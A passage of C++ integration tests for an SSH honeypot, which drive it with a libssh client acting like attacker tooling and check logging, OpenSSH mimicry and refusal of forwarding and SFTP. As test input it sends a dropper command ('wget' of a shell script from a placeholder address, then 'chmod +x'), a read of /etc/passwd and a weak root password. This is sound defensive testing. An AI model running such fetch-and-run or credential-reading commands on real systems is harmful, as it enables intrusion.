// End to end tests against a real SSH server.
//
// The service is started on an ephemeral port and driven with a real libssh
// client, so what is exercised is the protocol path an attacker takes, not a
// mock of it. These are the tests that would catch a channel policy that is
// correct in the unit tests and wrong on the wire.

#include <arapuca/core/config.hpp>
#include <arapuca/core/event_bus.hpp>
#include <arapuca/core/limits.hpp>
#include <arapuca/enrich/geoip.hpp>
#include <arapuca/enrich/mitre_mapper.hpp>
#include <arapuca/ssh/auth_policy.hpp>
#include <arapuca/ssh/shell.hpp>
#include <arapuca/ssh/ssh_service.hpp>
#include <arapuca/ssh/vfs.hpp>

#include "../support/accepted_socket.hpp"

#include <libssh/libssh.h>

#include <arpa/inet.h>
#include <gtest/gtest.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>

#include <algorithm>
#include <array>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <optional>
#include <string>
#include <thread>
#include <vector>

namespace {

using arapuca::core::Event;
using arapuca::core::EventBus;
using arapuca::core::EventType;
using namespace std::chrono_literals;

/// Owns a running honeypot and everything it borrows.
class Honeypot {
public:
    /// `ssh_hostname` names the host the shell answers as; empty keeps the
    /// shipped one.
    explicit Honeypot(const std::string& ssh_hostname = "", const std::string& credentials = "") {
        // One host key set for the whole process: generating the RSA
        // key per honeypot would add seconds to every test. The keys
        // are not what these tests vary.
        static const std::filesystem::path kSharedKeys =
            std::filesystem::temp_directory_path() /
            ("arapuca-itest-keys-" + std::to_string(::getpid()));
        key_dir_ = kSharedKeys;
        std::filesystem::create_directories(key_dir_);

        config_.sensor_name = "arapuca-itest";
        config_.ssh.port = 0;  // ephemeral, so parallel runs do not collide
        if (!ssh_hostname.empty()) {
            config_.ssh.hostname = ssh_hostname;
        }
        config_.ssh.host_key = key_dir_ / "host_ed25519";
        config_.ssh.session_timeout = 5s;
        config_.ssh.max_sessions = 16;
        config_.ssh.max_sessions_per_ip = 8;

        auth_ = arapuca::ssh::AuthPolicy::from_yaml(credentials.empty() ? R"(
credentials:
  - { username: "root", password: "123456" }
)"
                                                                        : credentials);
        filesystem_ =
            arapuca::ssh::Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
        mitre_ = arapuca::enrich::MitreMapper::from_file(std::string(ARAPUCA_CONFIG_DIR) +
                                                         "/mitre.yaml");

        arapuca::ssh::SshDependencies deps;
        deps.config = &config_;
        deps.bus = &bus_;
        deps.registry = &registry_;
        deps.auth = &auth_;
        deps.filesystem = &filesystem_;
        deps.mitre = &mitre_;
        deps.geo = &geo_;
        deps.on_capture = [this](arapuca::ssh::CaptureRequest request) {
            const std::lock_guard<std::mutex> lock(capture_mutex_);
            captured_.push_back(std::move(request));
        };

        service_ = std::make_unique<arapuca::ssh::SshService>(std::move(deps));
        service_->start();
    }

    Honeypot(const Honeypot&) = delete;
    Honeypot& operator=(const Honeypot&) = delete;
    Honeypot(Honeypot&&) = delete;
    Honeypot& operator=(Honeypot&&) = delete;

    ~Honeypot() {
        service_->stop();
    }

    [[nodiscard]] std::uint16_t port() const {
        return service_->port();
    }

    /// Drain everything published so far, waiting briefly for stragglers.
    std::vector<Event> events() {
        std::vector<Event> out;
        for (int i = 0; i < 40; ++i) {
            bus_.consume(out, 256, 25ms);
            if (!out.empty() && has(out, EventType::SshSessionEnd)) {
                break;
            }
        }
        return out;
    }

    static bool has(const std::vector<Event>& events, EventType type) {
        return std::any_of(events.begin(), events.end(), [type](const Event& event) {
            return event.type == type;
        });
    }

    static std::vector<Event> of_type(const std::vector<Event>& events, EventType type) {
        std::vector<Event> out;
        std::copy_if(
            events.begin(), events.end(), std::back_inserter(out), [type](const Event& event) {
                return event.type == type;
            });
        return out;
    }

    std::vector<arapuca::ssh::CaptureRequest> captured() {
        const std::lock_guard<std::mutex> lock(capture_mutex_);
        return captured_;
    }

private:
    std::filesystem::path key_dir_;
    arapuca::core::Config config_;
    EventBus bus_{4096};
    arapuca::ssh::CommandRegistry registry_ = arapuca::ssh::CommandRegistry::standard();
    arapuca::ssh::AuthPolicy auth_;
    arapuca::ssh::Vfs filesystem_;
    arapuca::enrich::MitreMapper mitre_;
    arapuca::enrich::GeoIp geo_;
    std::unique_ptr<arapuca::ssh::SshService> service_;

    std::mutex capture_mutex_;
    std::vector<arapuca::ssh::CaptureRequest> captured_;
};

/// Minimal libssh client, in the shape an attacker's tooling would use it.
class Client {
public:
    explicit Client(std::uint16_t port) : session_(ssh_new()) {
        const std::string host = "127.0.0.1";
        const int number = port;
        const int verbosity = SSH_LOG_NOLOG;
        const long timeout = 5;
        ssh_options_set(session_, SSH_OPTIONS_HOST, host.c_str());
        ssh_options_set(session_, SSH_OPTIONS_PORT, &number);
        ssh_options_set(session_, SSH_OPTIONS_LOG_VERBOSITY, &verbosity);
        ssh_options_set(session_, SSH_OPTIONS_TIMEOUT, &timeout);
        ssh_options_set(session_, SSH_OPTIONS_STRICTHOSTKEYCHECK, "no");
    }

    Client(const Client&) = delete;
    Client& operator=(const Client&) = delete;
    Client(Client&&) = delete;
    Client& operator=(Client&&) = delete;

    ~Client() {
        if (channel_ != nullptr) {
            ssh_channel_close(channel_);
            ssh_channel_free(channel_);
        }
        ssh_disconnect(session_);
        ssh_free(session_);
    }

    bool connect() {
        return ssh_connect(session_) == SSH_OK;
    }

    /// Offer a fresh Ed25519 key, as a bot with a stolen key would: the
    /// query first, then the signed attempt if the server asks for it.
    int offer_key(const std::string& user) {
        ssh_options_set(session_, SSH_OPTIONS_USER, user.c_str());
        ssh_key key = nullptr;
        if (ssh_pki_generate(SSH_KEYTYPE_ED25519, 0, &key) != SSH_OK) {
            return SSH_AUTH_ERROR;
        }
        ssh_key pub = nullptr;
        (void)ssh_pki_export_privkey_to_pubkey(key, &pub);
        const int query = ssh_userauth_try_publickey(session_, nullptr, pub);
        const int result =
            query == SSH_AUTH_SUCCESS ? ssh_userauth_publickey(session_, nullptr, key) : query;
        ssh_key_free(pub);
        ssh_key_free(key);
        return result;
    }

    /// One unsigned publickey query with a fresh key.
    int query_key(const std::string& user) {
        ssh_options_set(session_, SSH_OPTIONS_USER, user.c_str());
        ssh_key key = nullptr;
        if (ssh_pki_generate(SSH_KEYTYPE_ED25519, 0, &key) != SSH_OK) {
            return SSH_AUTH_ERROR;
        }
        ssh_key pub = nullptr;
        (void)ssh_pki_export_privkey_to_pubkey(key, &pub);
        const int result = ssh_userauth_try_publickey(session_, nullptr, pub);
        ssh_key_free(pub);
        ssh_key_free(key);
        return result;
    }

    /// The methods the server offers, as `ssh -v` would list them.
    int auth_methods(const std::string& user) {
        ssh_options_set(session_, SSH_OPTIONS_USER, user.c_str());
        (void)ssh_userauth_none(session_, nullptr);
        return ssh_userauth_list(session_, nullptr);
    }

    /// Keyboard-interactive: take the prompt, answer it, be refused.
    /// Returns the prompt text, or empty if none was offered.
    std::string keyboard_interactive(const std::string& user, const std::string& answer) {
        ssh_options_set(session_, SSH_OPTIONS_USER, user.c_str());
        if (ssh_userauth_kbdint(session_, nullptr, nullptr) != SSH_AUTH_INFO) {
            return {};
        }
        if (ssh_userauth_kbdint_getnprompts(session_) < 1) {
            return {};
        }
        char echo = 1;
        const char* prompt = ssh_userauth_kbdint_getprompt(session_, 0, &echo);
        std::string text = prompt == nullptr ? "" : prompt;
        if (echo != 0) {
            text += " (echo on!)";
        }
        ssh_userauth_kbdint_setanswer(session_, 0, answer.c_str());
        if (ssh_userauth_kbdint(session_, nullptr, nullptr) == SSH_AUTH_SUCCESS) {
            return "accepted!";
        }
        return text;
    }

    [[nodiscard]] std::string negotiated() const {
        std::string out = ssh_get_serverbanner(session_);
        out += " kex=";
        out += ssh_get_kex_algo(session_);
        out += " cipher=";
        out += ssh_get_cipher_in(session_);
        out += " mac=";
        out += ssh_get_hmac_in(session_);
        return out;
    }

    int authenticate(const std::string& user, const std::string& password) {
        ssh_options_set(session_, SSH_OPTIONS_USER, user.c_str());
        return ssh_userauth_password(session_, nullptr, password.c_str());
    }

    bool open_session_channel() {
        channel_ = ssh_channel_new(session_);
        return channel_ != nullptr && ssh_channel_open_session(channel_) == SSH_OK;
    }

    /// Try to open a direct-tcpip channel, which the honeypot must refuse.
    bool open_forward(const std::string& host, int port) {
        ssh_channel channel = ssh_channel_new(session_);
        if (channel == nullptr) {
            return false;
        }
        const bool opened =
            ssh_channel_open_forward(channel, host.c_str(), port, "127.0.0.1", 1234) == SSH_OK;
        ssh_channel_free(channel);
        return opened;
    }

    /// Ask the server to listen and forward back, as ssh -R does.
    bool listen_forward(int port) {
        int bound = 0;
        return ssh_channel_listen_forward(session_, "127.0.0.1", port, &bound) == SSH_OK;
    }

    bool request_subsystem(const std::string& name) {
        if (channel_ == nullptr) {
            return false;
        }
        return ssh_channel_request_subsystem(channel_, name.c_str()) == SSH_OK;
    }

    bool request_shell() {
        return channel_ != nullptr && ssh_channel_request_pty(channel_) == SSH_OK &&
               ssh_channel_request_shell(channel_) == SSH_OK;
    }

    bool request_exec(const std::string& command) {
        return channel_ != nullptr && ssh_channel_request_exec(channel_, command.c_str()) == SSH_OK;
    }

    void write(const std::string& text) {
        if (channel_ != nullptr) {
            ssh_channel_write(channel_, text.data(), static_cast<std::uint32_t>(text.size()));
        }
    }

    /// Read until the deadline, returning everything that arrived.
    std::string read_for(std::chrono::milliseconds budget) {
        std::string out;
        const auto deadline = std::chrono::steady_clock::now() + budget;
        std::array<char, 4096> buffer{};
        while (std::chrono::steady_clock::now() < deadline && channel_ != nullptr) {
            const int read = ssh_channel_read_timeout(
                channel_, buffer.data(), static_cast<std::uint32_t>(buffer.size()), 0, 100);
            if (read > 0) {
                out.append(buffer.data(), static_cast<std::size_t>(read));
            } else if (read < 0) {
                break;
            }
        }
        return out;
    }

    /// Read until `needle` arrives or the budget runs out.
    std::string read_until(const std::string& needle, std::chrono::milliseconds budget = 5000ms) {
        std::string out;
        const auto deadline = std::chrono::steady_clock::now() + budget;
        std::array<char, 4096> buffer{};
        while (out.find(needle) == std::string::npos &&
               std::chrono::steady_clock::now() < deadline && channel_ != nullptr) {
            const int read = ssh_channel_read_timeout(
                channel_, buffer.data(), static_cast<std::uint32_t>(buffer.size()), 0, 100);
            if (read > 0) {
                out.append(buffer.data(), static_cast<std::size_t>(read));
            } else if (read < 0) {
                break;
            }
        }
        return out;
    }

private:
    ssh_session session_;
    ssh_channel channel_ = nullptr;
};

// --- tests ----------------------------------------------------------------

TEST(SshServer, StartsAndBindsAnEphemeralPort) {
    const Honeypot honeypot;
    EXPECT_GT(honeypot.port(), 0);
}

TEST(SshServer, GeneratesAHostKeyOnFirstRun) {
    const auto path = std::filesystem::temp_directory_path() / "arapuca-key-test/host_key";
    std::filesystem::remove_all(path.parent_path());

    EXPECT_NO_THROW({ arapuca::ssh::SshService::ensure_host_key(path); });
    ASSERT_TRUE(std::filesystem::exists(path));
    // Private from creation, not chmodded private after a readable
    // window: no group or other bits on a fresh key.
    const auto mode = std::filesystem::status(path).permissions();
    EXPECT_EQ(std::filesystem::perms::none,
              mode & (std::filesystem::perms::group_all | std::filesystem::perms::others_all));

    // A stable fingerprint across restarts matters: a changed host key makes
    // an attacker's client print a warning and the attacker leave.
    const auto first = std::filesystem::last_write_time(path);
    arapuca::ssh::SshService::ensure_host_key(path);
    EXPECT_EQ(first, std::filesystem::last_write_time(path));

    std::filesystem::remove_all(path.parent_path());
}

// A key left readable by an older build or a careless copy is tightened on
// the next start, not only when it is first written.
TEST(SshServer, AnExistingHostKeyIsMadePrivate) {
    const auto path = std::filesystem::temp_directory_path() / "arapuca-key-mode/host_key";
    std::filesystem::remove_all(path.parent_path());
    arapuca::ssh::SshService::ensure_host_key(path);
    std::filesystem::permissions(
        path,
        std::filesystem::perms::owner_read | std::filesystem::perms::owner_write |
            std::filesystem::perms::group_read | std::filesystem::perms::others_read);

    arapuca::ssh::SshService::ensure_host_key(path);
    const auto mode = std::filesystem::status(path).permissions();
    EXPECT_EQ(std::filesystem::perms::none,
              mode & (std::filesystem::perms::group_all | std::filesystem::perms::others_all));
    std::filesystem::remove_all(path.parent_path());
}

// A link planted where the host key will be generated is refused, not
// written through: the key must not land in a file someone else chose.
TEST(SshServer, APlantedHostKeyLinkIsRefused) {
    const auto dir = std::filesystem::temp_directory_path() / "arapuca-key-planted";
    std::filesystem::remove_all(dir);
    std::filesystem::create_directories(dir);
    const auto victim = dir / "victim";
    {
        std::ofstream out(victim);
        out << "keep me\n";
    }
    std::filesystem::create_symlink(dir / "nowhere", dir / "host_key");
    EXPECT_THROW(
        { arapuca::ssh::SshService::ensure_host_key(dir / "host_key"); }, arapuca::ssh::SshError);
    EXPECT_FALSE(std::filesystem::exists(dir / "nowhere"));
    std::ifstream in(victim);
    std::string kept;
    std::getline(in, kept);
    EXPECT_EQ("keep me", kept);
    std::filesystem::remove_all(dir);
}

// A link to a regular file is refused too: accepting it chmodded the
// target and served a key someone else chose.
TEST(SshServer, AHostKeyLinkToARegularFileIsRefused) {
    const auto dir = std::filesystem::temp_directory_path() / "arapuca-key-linked";
    std::filesystem::remove_all(dir);
    std::filesystem::create_directories(dir);
    const auto victim = dir / "victim";
    {
        std::ofstream out(victim);
        out << "attacker key material\n";
    }
    std::filesystem::permissions(
        victim,
        std::filesystem::perms::owner_read | std::filesystem::perms::owner_write |
            std::filesystem::perms::group_read | std::filesystem::perms::others_read,
        std::filesystem::perm_options::replace);
    std::filesystem::create_symlink(victim, dir / "host_key");
    EXPECT_THROW(
        { arapuca::ssh::SshService::ensure_host_key(dir / "host_key"); }, arapuca::ssh::SshError);
    // The target was neither chmodded nor rewritten.
    const auto mode = std::filesystem::status(victim).permissions();
    EXPECT_NE(std::filesystem::perms::none, mode & std::filesystem::perms::others_read);
    std::ifstream in(victim);
    std::string kept;
    std::getline(in, kept);
    EXPECT_EQ("attacker key material", kept);
    std::filesystem::remove_all(dir);
}

// An empty key file, left by a crash between create and export, is
// regenerated instead of being read as an existing key for ever.
TEST(SshServer, AnEmptyHostKeyIsRegenerated) {
    const auto dir = std::filesystem::temp_directory_path() / "arapuca-key-empty";
    std::filesystem::remove_all(dir);
    std::filesystem::create_directories(dir);
    { const std::ofstream empty(dir / "host_key"); }
    ASSERT_EQ(0U, std::filesystem::file_size(dir / "host_key"));

    EXPECT_NO_THROW({ arapuca::ssh::SshService::ensure_host_key(dir / "host_key"); });
    EXPECT_GT(std::filesystem::file_size(dir / "host_key"), 0U);
    const auto mode = std::filesystem::status(dir / "host_key").permissions();
    EXPECT_EQ(std::filesystem::perms::none,
              mode & (std::filesystem::perms::group_all | std::filesystem::perms::others_all));
    std::filesystem::remove_all(dir);
}

TEST(SshServer, AHardLinkedHostKeyIsRefusedAndConcurrentStartsAgree) {
    const auto dir = std::filesystem::temp_directory_path() / "arapuca-key-hardlink";
    std::filesystem::remove_all(dir);
    std::filesystem::create_directories(dir);
    const auto path = dir / "host_key";
    arapuca::ssh::SshService::ensure_host_key(path);
    std::filesystem::create_hard_link(path, dir / "other_name");
    EXPECT_THROW({ arapuca::ssh::SshService::ensure_host_key(path); }, arapuca::ssh::SshError);
    std::filesystem::remove_all(dir);

    const auto race_dir = std::filesystem::temp_directory_path() / "arapuca-key-race";
    std::filesystem::remove_all(race_dir);
    std::vector<std::thread> starters;
    starters.reserve(4);
    for (int i = 0; i < 4; ++i) {
        starters.emplace_back(
            [&] { arapuca::ssh::SshService::ensure_host_key(race_dir / "host_key"); });
    }
    for (auto& starter : starters) {
        starter.join();
    }
    EXPECT_GT(std::filesystem::file_size(race_dir / "host_key"), 0U);
    std::filesystem::remove_all(race_dir);
}

// One connection cannot try passwords for ever: after the cap the server
// ends it, and the attempts past the cap are not recorded.
TEST(SshServer, OneConnectionGetsALimitedNumberOfPasswords) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        for (std::size_t i = 0; i < arapuca::limits::kMaxAuthAttemptsPerConnection + 5; ++i) {
            if (client.authenticate("root", "wrong-" + std::to_string(i)) == SSH_AUTH_ERROR) {
                break;
            }
        }
    }
    const auto attempts = Honeypot::of_type(honeypot.events(), EventType::SshAuthAttempt);
    // OpenSSH's MaxAuthTries default, exactly: the seventh password is
    // never recorded because the connection is already gone.
    EXPECT_EQ(attempts.size(), arapuca::limits::kMaxAuthAttemptsPerConnection);
    EXPECT_EQ(6U, arapuca::limits::kMaxAuthAttemptsPerConnection);
    // The configured port is 0 in the tests; the events name the bound one.
    for (const auto& attempt : attempts) {
        EXPECT_EQ(honeypot.port(), attempt.dst_port);
    }
}

// The wire offers the methods an OpenSSH server offers, and the
// negotiated algorithms are from its lists, not libssh's defaults.
TEST(SshServer, AuthMethodsAndAlgorithmsLookLikeOpenSsh) {
    const Honeypot honeypot;
    Client client(honeypot.port());
    ASSERT_TRUE(client.connect());
    const unsigned methods = static_cast<unsigned>(client.auth_methods("root"));
    EXPECT_TRUE(methods & SSH_AUTH_METHOD_PASSWORD) << methods;
    EXPECT_TRUE(methods & SSH_AUTH_METHOD_PUBLICKEY) << methods;
    EXPECT_TRUE(methods & SSH_AUTH_METHOD_INTERACTIVE) << methods;
    const std::string negotiated = client.negotiated();
    EXPECT_NE(std::string::npos, negotiated.find("OpenSSH_8.9p1")) << negotiated;
    EXPECT_NE(std::string::npos, negotiated.find("kex=curve25519-sha256")) << negotiated;
    EXPECT_NE(std::string::npos, negotiated.find("cipher=chacha20-poly1305@openssh.com"))
        << negotiated;
}

// Keyboard-interactive prompts for a password with echo off and refuses
// the answer, as a PAM password prompt on a real server would.
TEST(SshServer, KeyboardInteractivePromptsAndRefuses) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        EXPECT_EQ("Password: ", client.keyboard_interactive("root", "123456"));
    }
    const auto attempts = Honeypot::of_type(honeypot.events(), EventType::SshAuthAttempt);
    const auto kbd = std::ranges::find_if(attempts, [](const auto& attempt) {
        return attempt.detail.at("auth_method").template get<std::string>() ==
               "keyboard-interactive";
    });
    ASSERT_NE(attempts.end(), kbd);
    EXPECT_FALSE(kbd->detail.at("accepted").get<bool>());
}

// A refused public key is still recorded with its type and fingerprint:
// the key identifies the operator across addresses.
TEST(SshServer, AnOfferedKeyIsRecordedByItsFingerprint) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        EXPECT_NE(SSH_AUTH_SUCCESS, client.offer_key("root"));
    }
    const auto attempts = Honeypot::of_type(honeypot.events(), EventType::SshAuthAttempt);
    const auto key = std::ranges::find_if(attempts, [](const auto& attempt) {
        return attempt.detail.at("auth_method").template get<std::string>() == "publickey";
    });
    ASSERT_NE(attempts.end(), key);
    EXPECT_EQ("ssh-ed25519", key->detail.at("key_type").get<std::string>());
    EXPECT_TRUE(key->detail.at("key_fingerprint").get<std::string>().starts_with("SHA256:"));
}

TEST(SshServer, RefusedLoginIsRecorded) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        EXPECT_NE(SSH_AUTH_SUCCESS, client.authenticate("root", "wrong-password"));
    }

    const auto events = honeypot.events();
    const auto attempts = Honeypot::of_type(events, EventType::SshAuthAttempt);
    ASSERT_FALSE(attempts.empty());

    const auto& attempt = attempts.front();
    EXPECT_EQ("root", attempt.detail.at("username").get<std::string>());
    EXPECT_EQ("wrong-password", attempt.detail.at("password").get<std::string>());
    EXPECT_FALSE(attempt.detail.at("accepted").get<bool>());
    // A brute force attempt is tagged whether it succeeded or not.
    ASSERT_TRUE(attempt.mitre.has_value());
    EXPECT_EQ("T1110", attempt.mitre.value_or(arapuca::core::Mitre{}).technique_id);
}

// A failed password takes OpenSSH's failure delay, not the ~100 ms the
// service used to answer in: the refusal is timed, with variation.
TEST(SshServer, FailedPasswordIsDelayed) {
    const Honeypot honeypot;
    Client client(honeypot.port());
    ASSERT_TRUE(client.connect());
    const auto start = std::chrono::steady_clock::now();
    EXPECT_NE(SSH_AUTH_SUCCESS, client.authenticate("root", "wrong-password"));
    const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - start);
    EXPECT_GE(elapsed.count(), 180) << elapsed.count();
    EXPECT_LE(elapsed.count(), 2000) << elapsed.count();
}

TEST(SshServer, AcceptedLoginReachesAShell) {
    Honeypot honeypot;
    std::string banner;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        banner = client.read_for(500ms);
    }

    EXPECT_NE(std::string::npos, banner.find("Ubuntu"));
    EXPECT_NE(std::string::npos, banner.find("root@"));

    const auto events = honeypot.events();
    EXPECT_TRUE(Honeypot::has(events, EventType::SshSessionStart));
    EXPECT_TRUE(Honeypot::has(events, EventType::SshSessionEnd));
}

// The prompt names the host the sensor is configured as, not the shipped
// one: the shell reads ssh.hostname from the configuration.
TEST(SshServer, PromptNamesTheConfiguredHost) {
    const Honeypot honeypot("srv-au-01");
    std::string banner;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        banner = client.read_for(500ms);
    }

    EXPECT_NE(std::string::npos, banner.find("root@srv-au-01"));
    EXPECT_EQ(std::string::npos, banner.find("srv-web-03"));
}

TEST(SshServer, CommandsAreAnsweredAndRecorded) {
    Honeypot honeypot;
    std::string output;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        (void)client.read_for(300ms);

        client.write("whoami\r");
        output += client.read_for(400ms);
        client.write("cat /etc/passwd\r");
        output += client.read_for(400ms);
        client.write("exit\r");
        (void)client.read_for(300ms);
    }

    EXPECT_NE(std::string::npos, output.find("root"));
    EXPECT_NE(std::string::npos, output.find("root:x:0:0"));

    const auto commands = Honeypot::of_type(honeypot.events(), EventType::SshCommand);
    ASSERT_GE(commands.size(), 2U);
    EXPECT_EQ("whoami", commands[0].detail.at("command").get<std::string>());
    EXPECT_EQ(1, commands[0].detail.at("seq").get<int>());
    EXPECT_EQ("cat /etc/passwd", commands[1].detail.at("command").get<std::string>());
    ASSERT_TRUE(commands[1].mitre.has_value());
    EXPECT_EQ("T1003.008", commands[1].mitre.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(SshServer, CommandEventsCarrySegmentsAndStderrBytes) {
    Honeypot honeypot;
    std::string output;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        (void)client.read_for(300ms);

        client.write("whoami | cat\r");
        output += client.read_for(400ms);
        client.write("ls /nope\r");
        output += client.read_for(400ms);
        client.write("exit\r");
        (void)client.read_for(300ms);
    }

    const auto commands = Honeypot::of_type(honeypot.events(), EventType::SshCommand);
    ASSERT_GE(commands.size(), 2U);
    EXPECT_EQ("whoami | cat", commands[0].detail.at("command").get<std::string>());
    EXPECT_EQ(2, commands[0].detail.at("segments").get<int>());
    // The interactive shell merges stderr into the output, so its event
    // carries no separate stderr bytes; the exec request below does.
    EXPECT_EQ(0, commands[0].detail.at("stderr_bytes").get<int>());
    EXPECT_EQ("ls /nope", commands[1].detail.at("command").get<std::string>());
    EXPECT_EQ(1, commands[1].detail.at("segments").get<int>());
    EXPECT_EQ(0, commands[1].detail.at("stderr_bytes").get<int>());
}

TEST(SshServer, ExecRequestCarriesStderrBytes) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_exec("ls /nope"));
        (void)client.read_for(500ms);
    }

    const auto commands = Honeypot::of_type(honeypot.events(), EventType::SshCommand);
    ASSERT_FALSE(commands.empty());
    EXPECT_EQ("ls /nope", commands.front().detail.at("command").get<std::string>());
    EXPECT_EQ(1, commands.front().detail.at("segments").get<int>());
    // Non-interactive: the error stays on its own stream, so the event
    // counts its bytes. (The client's stdout read sees nothing of it: the
    // service writes it to the channel's stderr.)
    EXPECT_GT(commands.front().detail.at("stderr_bytes").get<int>(), 0);
}

TEST(SshServer, TwoLoginsRunAtOnce) {
    Honeypot honeypot;
    std::string first_output;
    std::string second_output;
    {
        Client first(honeypot.port());
        Client second(honeypot.port());
        ASSERT_TRUE(first.connect());
        ASSERT_TRUE(second.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, first.authenticate("root", "123456"));
        ASSERT_EQ(SSH_AUTH_SUCCESS, second.authenticate("root", "123456"));
        ASSERT_TRUE(first.open_session_channel());
        ASSERT_TRUE(second.open_session_channel());
        ASSERT_TRUE(first.request_shell());
        ASSERT_TRUE(second.request_shell());
        (void)first.read_for(300ms);
        (void)second.read_for(300ms);

        first.write("echo from-first\r");
        second.write("echo from-second\r");
        first_output = first.read_for(400ms);
        second_output = second.read_for(400ms);
    }

    EXPECT_NE(first_output.find("from-first"), std::string::npos);
    EXPECT_NE(second_output.find("from-second"), std::string::npos);

    const auto starts = Honeypot::of_type(honeypot.events(), EventType::SshSessionStart);
    EXPECT_EQ(starts.size(), 2U);
}

// Safety invariant S10, on the wire rather than in a unit test.
TEST(SshServer, PortForwardingIsRefusedAndRecorded) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        EXPECT_FALSE(client.open_forward("198.51.100.1", 25))
            << "the honeypot must never be usable as a proxy";
    }

    const auto denied = Honeypot::of_type(honeypot.events(), EventType::SshChannelDenied);
    ASSERT_FALSE(denied.empty());
    EXPECT_EQ("direct-tcpip", denied.front().detail.at("request_type").get<std::string>());
    EXPECT_EQ("198.51.100.1", denied.front().detail.at("target_host").get<std::string>());
    EXPECT_EQ(25, denied.front().detail.at("target_port").get<int>());
}

// Once the session channel is open the honeypot waits for a shell or exec
// request. A forward asked for then, as ssh -L and ssh -R do after login,
// was refused there without an event.
TEST(SshServer, ForwardsAfterTheSessionChannelAreRecorded) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        EXPECT_FALSE(client.open_forward("198.51.100.1", 25));
        EXPECT_FALSE(client.listen_forward(8022));
    }

    const auto denied = Honeypot::of_type(honeypot.events(), EventType::SshChannelDenied);
    std::vector<std::string> types;
    types.reserve(denied.size());
    for (const auto& event : denied) {
        types.push_back(event.detail.at("request_type").get<std::string>());
    }
    EXPECT_NE(types.end(), std::find(types.begin(), types.end(), "direct-tcpip"));
    EXPECT_NE(types.end(), std::find(types.begin(), types.end(), "tcpip-forward"));
}

TEST(SshServer, SubsystemsAreRefusedAndRecorded) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        EXPECT_FALSE(client.request_subsystem("sftp")) << "SFTP would be a real file transfer path";
    }

    const auto denied = Honeypot::of_type(honeypot.events(), EventType::SshChannelDenied);
    ASSERT_FALSE(denied.empty());
    EXPECT_EQ("subsystem", denied.front().detail.at("request_type").get<std::string>());
}

// The single most valuable thing a honeypot captures.
TEST(SshServer, DropperOneLinerHandsTheUrlToTheCaptureEngine) {
    Honeypot honeypot;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_shell());
        (void)client.read_for(300ms);

        client.write("cd /tmp; wget http://198.51.100.9/bot.sh; chmod +x bot.sh\r");
        (void)client.read_for(500ms);
        client.write("exit\r");
        (void)client.read_for(200ms);
    }

    const auto captured = honeypot.captured();
    ASSERT_EQ(1U, captured.size());
    EXPECT_EQ("http://198.51.100.9/bot.sh", captured.front().url);
    EXPECT_FALSE(captured.front().session_id.empty());

    const auto commands = Honeypot::of_type(honeypot.events(), EventType::SshCommand);
    ASSERT_FALSE(commands.empty());
    ASSERT_TRUE(commands.front().mitre.has_value());
    EXPECT_EQ("T1105", commands.front().mitre.value_or(arapuca::core::Mitre{}).technique_id);
}

TEST(SshServer, ExecRequestIsAnsweredAndRecorded) {
    Honeypot honeypot;
    std::string output;
    {
        Client client(honeypot.port());
        ASSERT_TRUE(client.connect());
        ASSERT_EQ(SSH_AUTH_SUCCESS, client.authenticate("root", "123456"));
        ASSERT_TRUE(client.open_session_channel());
        ASSERT_TRUE(client.request_exec("uname -a"));
        output = client.read_for(500ms);
    }

    EXPECT_NE(std::string::npos, output.find("GNU/Linux"));
    const auto all = honeypot.events();
    const auto commands = Honeypot::of_type(all, EventType::SshCommand);
    ASSERT_FALSE(commands.empty());
    EXPECT_EQ("uname -a", commands.front().detail.at("command").get<std::string>());

    // An exec one shot says so at session end, with no pty behind it.
    const auto ends = Honeypot::of_type(all, EventType::SshSessionEnd);
    ASSERT_FALSE(ends.empty());
    EXPECT_EQ("exec", ends.front().detail.at("channel_mode").get<std::string>());
